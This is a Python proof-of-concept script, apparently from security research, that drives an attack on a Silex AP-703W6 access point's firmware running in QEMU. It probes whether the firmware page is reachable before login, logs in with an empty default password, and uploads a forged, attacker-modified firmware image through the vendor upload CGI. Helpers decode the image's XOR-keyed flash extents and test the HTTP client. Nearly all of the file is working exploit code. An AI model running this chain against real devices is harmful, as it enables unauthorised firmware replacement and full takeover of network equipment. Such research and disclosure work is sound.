#!/usr/bin/env python3
"""Host-side (LAN-side) driver of the full-system PoC: Silex AP-703W6 E model 2.2.0 userland in
QEMU virt.  It sends the same requests an attacker on the LAN would send, to the 127.0.0.1 port
that run_vm.py forwarded to the vendor lighttpd (raw HTTP/1.0, no cookies unless the server sets
them).  Every request/response transcript is written verbatim into <out_dir>.

usage:
  python3 poc_web.py selftest
  python3 poc_web.py <out_dir> <forged.bin>      (<out_dir> holds host_port written by run_vm.py)
"""
import hashlib, json, re, socket, sys, threading, time
from pathlib import Path


def http(port, method, path, body=b'', headers=(), timeout=60, save=None):
    """One HTTP/1.1 request, sent like curl sends it (large bodies: headers first, wait for
    "100 Continue", then the body).  Returns (status line, header lines, body)."""
    req = f'{method} {path} HTTP/1.1\r\nHost: 192.168.0.10\r\nUser-Agent: poc_b09_19\r\nAccept: */*\r\nConnection: close\r\n'
    req += ''.join(h + '\r\n' for h in headers)
    if method == 'POST':
        req += f'Content-Length: {len(body)}\r\n'
        if len(body) > 1024:
            req += 'Expect: 100-continue\r\n'
    req += '\r\n'
    s = socket.create_connection(('127.0.0.1', port), timeout=timeout)
    s.settimeout(timeout)
    s.sendall(req.encode('latin1'))
    raw = b''
    if method == 'POST' and len(body) > 1024:
        while b'\r\n\r\n' not in raw:          # interim "HTTP/1.1 100 Continue"
            c = s.recv(65536)
            if not c:
                break
            raw += c
        s.sendall(body)
    else:
        s.sendall(body)
    while True:
        try:
            c = s.recv(65536)
        except socket.timeout:
            raw += b'\n[poc: receive timeout]\n'
            break
        if not c:
            break
        raw += c
    s.close()
    if save:
        Path(save).write_bytes(raw)
    text = raw
    while text.startswith(b'HTTP/1.1 100'):        # drop interim responses
        text = text.partition(b'\r\n\r\n')[2]
    head, _, resp_body = text.partition(b'\r\n\r\n')
    lines = head.decode('latin1').split('\r\n')
    if any('chunked' in l.lower() for l in lines):  # de-chunk (CGI answers carry a length, just in case)
        out, rest = b'', resp_body
        while rest:
            n = int(rest.split(b'\r\n', 1)[0].split(b';')[0] or b'0', 16)
            rest = rest.partition(b'\r\n')[2]
            if n == 0:
                break
            out += rest[:n]
            rest = rest[n + 2:]
        resp_body = out
    return lines[0], lines[1:], resp_body


def show(tag, status, headers, body, body_chars=500, keep=None):
    print(f'--- {tag}: {status}', flush=True)
    for h in headers:
        print(f'    {h}')
    text = body.decode('latin1')
    if keep:
        text = '\n'.join(l for l in text.splitlines() if re.search(keep, l, re.I))
    text = re.sub(r'<[^>]+>', ' ', text)
    text = re.sub(r'[ \t]+', ' ', text)
    text = '\n'.join(l for l in text.splitlines() if l.strip())
    print(text[:body_chars], flush=True)


def extents(path):
    """Decode the three flash extents of a .VUP image -> {partition: (sha256, length, bytes)}."""
    data = Path(path).read_bytes()
    assert data[:4] == b'.VUP'
    fills = bytes.fromhex('c3 f3 bc 8a cc e5 d7 9f')
    # flash start -> (partition name of the stand-in table, decoded bytes)
    parts = {0x2a0000: ('0:APPSBL', bytearray()), 0x800000: ('rootfs', bytearray()),
             0x3c00000: ('0:WIFIFW', bytearray())}
    p = 0x4f
    while True:
        op, seq, address, size = struct_unpack(data, p)
        if seq == 0xffff:
            break
        key = fills[(seq - 1) % 8]
        for start, (name, buf) in parts.items():
            if start == address or (buf and address == start + len(buf)):
                buf.extend(b ^ key for b in data[p + 10:p + 10 + size])
        p += 12 + size
    return {name: (hashlib.sha256(bytes(buf)).hexdigest(), len(buf), bytes(buf))
            for name, buf in parts.values()}


def struct_unpack(data, p):
    op = int.from_bytes(data[p:p + 2], 'big')
    seq = int.from_bytes(data[p + 2:p + 4], 'big')
    address = int.from_bytes(data[p + 4:p + 8], 'big')
    size = int.from_bytes(data[p + 8:p + 10], 'big')
    return op, seq, address, size


def main(out, image):
    hp = int((out / 'host_port').read_text())
    image = Path(image)
    exp = extents(image)
    data = image.read_bytes()
    print('forged image sha256', hashlib.sha256(data).hexdigest(), len(data), 'bytes')
    print('expected sha256 of its decoded extents:')
    for name, (sha, n, _) in exp.items():
        print(f'    {name:10s} {n:9d} bytes  {sha}', flush=True)

    # 0. wait for the vendor web server
    deadline = time.monotonic() + 480
    r = None
    while time.monotonic() < deadline:
        try:
            r = http(hp, 'GET', '/login.htm?lang=eng', timeout=20, save=out / '01_login_page.raw')
            if ' 200 ' in r[0]:
                break
        except OSError:
            pass
        time.sleep(3)
    if r is None or ' 200 ' not in r[0]:
        print('web server not ready:', r and r[0])
        return 1
    show('GET /login.htm (vendor login page)', *r, body_chars=300)

    # 1. is the firmware page reachable BEFORE any login?
    r = http(hp, 'GET', '/private/mainte/firm_up_main.htm?lang=eng', save=out / '02_prelogin_firm_page.raw')
    show('GET /private/mainte/firm_up_main.htm BEFORE login', *r, body_chars=500)

    # 2. login with the EMPTY default password (ROOT_PASSWORD= in the default config)
    r = http(hp, 'POST', '/index.htm?lang=eng', b'LOGIN_PASSWORD=&LANG=eng',
             ['Content-Type: application/x-www-form-urlencoded'], save=out / '03_login_empty_password.raw')
    show('POST /index.htm  LOGIN_PASSWORD=<empty>', *r, body_chars=600)

    # 3. the firmware page after the empty-password login
    r = http(hp, 'GET', '/private/mainte/firm_up_main.htm?lang=eng', save=out / '04_firm_page_after_login.raw')
    show('GET /private/mainte/firm_up_main.htm AFTER login', *r, body_chars=900,
         keep=r'firm|upload|form|login')

    # 4. upload the attacker-modified image through the vendor CGI (multipart, field fileupload)
    mp = (b'--POCBOUNDARY\r\nContent-Disposition: form-data; name="fileupload"; '
          b'filename="AP-703W6_Em.bin"\r\nContent-Type: application/octet-stream\r\n\r\n'
          + data + b'\r\n--POCBOUNDARY--\r\n')
    t0 = time.monotonic()
    try:
        r = http(hp, 'POST', '/private/mainte/upload_main.htm?lang=eng', mp,
                 ['Content-Type: multipart/form-data; boundary=POCBOUNDARY'], timeout=400,
                 save=out / '05_upload_forged.raw')
        print(f'    (upload+parse took {time.monotonic() - t0:.1f} s)', flush=True)
        show('POST /private/mainte/upload_main.htm  fileupload=forged.bin', *r, body_chars=1500)
    except OSError as e:
        print('upload failed:', e)
    (out / 'poc_lan_done').write_text(time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()) + '\n')
    return 0


def selftest():
    """Check http() against a fake loopback server."""
    import tempfile
    hits = []
    s = socket.socket()
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(('127.0.0.1', 0))
    s.listen(4)
    port = s.getsockname()[1]

    def server():
        while True:
            c, _ = s.accept()
            buf = b''
            while b'\r\n\r\n' not in buf:
                buf += c.recv(65536)
            head, _, body = buf.partition(b'\r\n\r\n')
            n = int(re.search(rb'Content-Length: (\d+)', head).group(1))
            while len(body) < n:
                body += c.recv(65536)
            hits.append((head.split(b'\r\n')[0].decode(), len(body)))
            c.sendall(b'HTTP/1.0 200 OK\r\nContent-type: text/html\r\n\r\n<html><body>fake ' +
                      str(len(body)).encode() + b'</body></html>')
            c.close()

    threading.Thread(target=server, daemon=True).start()
    with tempfile.TemporaryDirectory() as d:
        st, hd, bd = http(port, 'POST', '/x', b'abc=def', ['Content-Type: x'], save=Path(d) / 'a.raw')
        assert st == 'HTTP/1.0 200 OK' and bd == b'<html><body>fake 7</body></html>', (st, hd, bd)
        assert hits[-1] == ('POST /x HTTP/1.1', 7), hits
        assert (Path(d) / 'a.raw').read_bytes().endswith(b'fake 7</body></html>')
    print('selftest OK')


if __name__ == '__main__':
    if sys.argv[1] == 'selftest':
        selftest()
    else:
        out = Path(sys.argv[1])
        out.mkdir(parents=True, exist_ok=True)
        sys.exit(main(out, sys.argv[2]))
